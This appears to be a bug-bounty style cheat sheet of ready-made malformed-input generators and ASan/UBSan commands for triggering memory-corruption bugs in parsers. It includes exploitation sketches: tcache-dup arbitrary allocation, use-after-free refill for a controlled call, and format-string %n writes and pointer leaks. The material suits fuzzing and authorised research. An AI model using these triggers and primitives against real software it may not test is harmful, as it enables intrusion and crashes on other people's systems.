# Crash Trigger Catalog — Minimal Malformed-Input Recipes (copy-paste ready)

Minimal patterns that drive each memory-corruption class, plus the sanitizer build/run commands to confirm
the crash. These are *triggers* — bytes/structures to feed a parser/handler — not web payloads. Adapt the
field names/offsets to your target's format. Always reproduce on your own/in-scope build, never live infra.

> **Build once, reuse everywhere** (ASan + UBSan, deterministic crashes):
> ```bash
> clang -g -O1 -fno-omit-frame-pointer -fsanitize=address,undefined -fno-sanitize-recover=all src.c -o t_asan
> export ASAN_OPTIONS="abort_on_error=1:detect_stack_use_after_return=1:quarantine_size_mb=512:max_redzone=2048:halt_on_error=1"
> export UBSAN_OPTIONS="print_stacktrace=1:halt_on_error=1:abort_on_error=1"
> ./t_asan ./trigger.bin        # or pipe to stdin / send to the socket
> ```

---

## TIER 1 — LENGTH-FIELD ABUSE (oversized / undersized / negative / zero)

The single highest-yield family on real parsers. Vary the length, keep the rest valid.

```python
# build_len_triggers.py — emit one file per length edge case for a [u32 len][body] format
import struct
MAGIC = b"FMT0"
for name, ln, body in [
    ("oversized",  0xFFFFFFFF, b"A"*16),     # huge length → memcpy past buffer (Steam Server Info shape)
    ("over_buf",   0x10000,    b"A"*16),     # > destination buffer but plausible
    ("negative",   0xFFFFFFFF, b"A"*16),     # reads as -1 if treated signed → wraps size_t
    ("zero",       0x00000000, b"A"*16),     # zero length → off-by-one / empty-alloc + write
    ("short_hdr",  0x00000002, b"A"*64),     # len < header_len → remaining = len-hdr UNDERFLOWS (PuTTY shape)
    ("one_over",   65,         b"A"*65),     # off-by-one vs a 64-byte buffer
]:
    open(f"trig_{name}.bin","wb").write(MAGIC + struct.pack("<I", ln) + body)
```
```
Watch for:  heap-buffer-overflow WRITE  (oversized / underflow)
            stack-buffer-overflow       (fixed local buffer + attacker len)
            UBSan unsigned/signed integer overflow on the size arithmetic (the underflow/negative cases)
Root cause: length read from input, not clamped to the destination size before memcpy/loop.
```

---

## TIER 2 — INTEGER OVERFLOW BEFORE ALLOCATION (count * size wrap)

```python
import struct
MAGIC = b"FMT0"
# [u32 count][u32 elem_size][elements...]  → alloc(count*elem_size), then write count elements
cases = [
    ("mul_wrap",  0x10001,     0x10000),   # 0x10001*0x10000 wraps 32-bit → tiny alloc, huge write
    ("add_wrap",  0xFFFFFFF0,  0x20),      # header + body wraps small
    ("huge_cnt",  0xFFFFFFFF,  1),         # massive loop bound
]
for name, cnt, esz in cases:
    open(f"trig_int_{name}.bin","wb").write(MAGIC + struct.pack("<II", cnt, esz) + b"B"*64)
```
```
Build with integer checks too:  -fsanitize=undefined,integer
Watch for:  UBSan "unsigned integer overflow" / "... cannot be represented in type 'size_t'"
            then heap-buffer-overflow WRITE at the consumer.
Root cause: size = count*elem (or header+body) wraps → undersized malloc → overflow on fill.
```

---

## TIER 3 — DEEP NESTING / RECURSION (native stack exhaustion)

```python
# Deeply nested structure → unbounded recursive-descent parse → native stack overflow (shopify-scripts $10k)
open("trig_nest.bin","wb").write(b"[" * 200000 + b"]" * 200000)   # JSON/array-like
# Or for a length-prefixed nested container: emit N levels of "container holds one child container".
def nest(depth):
    out = b""
    for _ in range(depth): out += b"\x01" + b"\x00"*3   # opcode=container, len placeholder
    return out
open("trig_recurse.bin","wb").write(nest(500000))
```
```
Watch for:  SEGV near the stack guard page / ASan stack-overflow / "stack-overflow" signature.
Run under a small stack to surface it faster:   (ulimit -s 256; ./t_asan ./trig_nest.bin)
Root cause: per-level native recursion with no depth cap on attacker nesting.
```

---

## TIER 4 — DOUBLE-FREE SEQUENCES

```c
// Minimal harness reproducing a double-free path (tcache dup).  build: clang -g -fsanitize=address df.c
#include <stdlib.h>
int main(void){
    char *a = malloc(64);
    free(a);
    free(a);            // ==> AddressSanitizer: attempting double-free
    return 0;
}
```
```c
// Realistic shape: an error path frees, then the caller's cleanup frees again.
int handle(const unsigned char *in, size_t n){
    char *buf = malloc(128);
    if (parse(in, n, buf) < 0) { free(buf); /* BUG: missing return */ }
    free(buf);          // double-free when parse() failed
    return 0;
}
// Trigger = any input that makes parse() return < 0.
```
```
tcache-dup exploitation (post-crash, in a controlled PoC) — demonstrate malloc-at-arbitrary-addr:
  a=malloc(64); free(a); free(a);
  x=malloc(64); *(void**)x = TARGET_ADDR;   // forge fd
  malloc(64); void* z = malloc(64);         // z == TARGET_ADDR  → write over a chosen object
Watch for:  "attempting double-free" (ASan).  Kernel analogue: double fdrop / double zone free.
```

---

## TIER 5 — USE-AFTER-FREE (refill the freed slot)

```c
// Minimal UAF: free then use.  build: clang -g -fsanitize=address uaf.c
#include <stdlib.h>
#include <string.h>
struct obj { void (*cb)(void); char data[56]; };
int main(void){
    struct obj *o = malloc(sizeof *o);
    free(o);                               // freed, pointer not nulled
    char *refill = malloc(sizeof *o);      // SAME size → tcache returns o's slot
    memset(refill, 0x41, sizeof *o);       // attacker bytes land in the freed object
    o->cb();                               // ==> heap-use-after-free READ of o->cb (==0x4141..) → controlled call
    return 0;
}
```
```
On a real target the "refill" is a same-size, content-controlled allocation reachable between free and use
(a string/buffer field you size+fill). Confirm control with a 0x41414141 marker in the dereferenced field.
Watch for:  heap-use-after-free READ/WRITE.  Field at fault-offset = the one to control (cb/vtable/len/ptr).
Kernel:     refill the same UMA zone / kmalloc cache via a sockopt/message/pipe allocation from the sandbox.
```

---

## TIER 6 — OFF-BY-ONE / SINGLE-BYTE OVERFLOW (poison null byte)

```c
char buf[64];
for (size_t i = 0; i <= len; i++) buf[i] = src[i];   // <= writes buf[len] — one past on len==64
// or:
strncpy(buf, src, sizeof buf); buf[sizeof buf] = 0;  // NUL written at buf[64]
```
```
Trigger: input exactly sizeof(buf) long.  ASan: heap/stack-buffer-overflow WRITE of size 1,
         "located 0 bytes to the right of a 64-byte region".
Impact:  a single null byte into the next chunk's size LSB can still chain (chunk overlap). Don't dismiss.
```

---

## TIER 7 — OOB READ (info leak / over-read)

```python
# [u16 offset][u16 length] used to slice into a fixed table without bounding → over-read, bytes echoed back
import struct
open("trig_oob_read.bin","wb").write(struct.pack("<HH", 0xFFF0, 0x40))   # offset+length past the table
```
```c
// classic over-read: declared length exceeds actual data, parser copies/echoes declared length
size_t declared = read_u16(in);           // attacker-controlled
send_back(buf, declared);                  // reads past buf → leaks adjacent heap/stack
```
```
Watch for:  heap-buffer-overflow READ / global-buffer-overflow READ; MSan use-of-uninitialized-value.
Value:      only useful if the over-read bytes reach the attacker (response/echo/error/timing) → ASLR leak.
```

---

## TIER 8 — FORMAT STRING

```c
printf(attacker);                 // attacker controls the format → %p leak, %n write
```
```
Triggers:   "%p %p %p %p %p %p"     → leak stack/libc/heap pointers (defeat ASLR)
            "%7$p"                  → leak a specific arg slot directly
            "AAAA%n"                → write the count-so-far to the pointer at the arg slot (WWW)
            "%100000x%7$hn"         → controlled value via field width + short write
Watch for:  ASan/SEGV on the %n write address; pointer leaks in the output.
```

---

## TIER 9 — TYPE CONFUSION (variant / union / type tag)

```python
# [u8 type][payload]  — set a type byte the parser uses to cast; choose a type whose handler reads a
# pointer field at an offset where you placed an integer.
import struct
# type 0x03 = "object with vtable at +0"; supply attacker bytes where the vtable ptr is expected
open("trig_typeconf.bin","wb").write(bytes([0x03]) + struct.pack("<Q", 0x4141414141414141) + b"C"*48)
```
```
Watch for:  UBSan "member call on address ... which does not point to an object of type 'X'",
            or SEGV dereferencing 0x4141414141414141 as a vtable/pointer.
Root cause: type tag/union discriminator from input drives a cast; field used at the wrong offset.
```

---

## TIER 10 — NULL DEREF (catalog for completeness — GATE before reporting)

```python
# Missing/zero field that the parser dereferences without a NULL check.
open("trig_null.bin","wb").write(b"FMT0" + b"\x00\x00\x00\x00")   # count=0 → loop body deref of NULL elem
```
```
Watch for:  SEGV on unknown address 0x000000000000 (READ).
GATE:       this is almost always BENIGN DoS. Do NOT report unless the deref is a CONTROLLABLE write
            (offset grows with attacker data) or it's a critical always-on daemon where DoS itself pays.
            Per the impact-first doctrine, spend the minimization budget on Tiers 1/2/4/5 instead.
```

---

## REPRO HARNESS SNIPPETS

```bash
# File-driven target:
./t_asan ./trig_oversized.bin
# stdin-driven:
./t_asan < ./trig_oversized.bin
# socket daemon (send a raw trigger packet — own/in-scope instance only):
python3 -c 'import socket,sys; s=socket.socket(); s.connect(("127.0.0.1",PORT)); s.send(open("trig.bin","rb").read())'
# libFuzzer: drop the trigger into the corpus and run a single input to confirm:
./fuzz ./trig_oversized.bin
# minimize any crashing input to the smallest trigger:
afl-tmin -i trig.bin -o trig.min -- ./t_asan @@
```

## MARKER-CONTROL CONFIRMATION (turn a crash into a primitive claim)

```
1. Replace the suspicious field/bytes with a recognizable marker: 0x41414141 / 0xdeadbeef / "AAAAAAAA".
2. Re-run under ASan/gdb.
3. Confirm the marker appears at: the fault address, the overwritten memory, the freed-slot field, or a
   register (RIP/PC). If it does → you control it → name the primitive (PC control / WWW / chosen OOB offset).
4. If the marker does NOT appear → keep mapping which input bytes reach the sink; no control = no report.
```
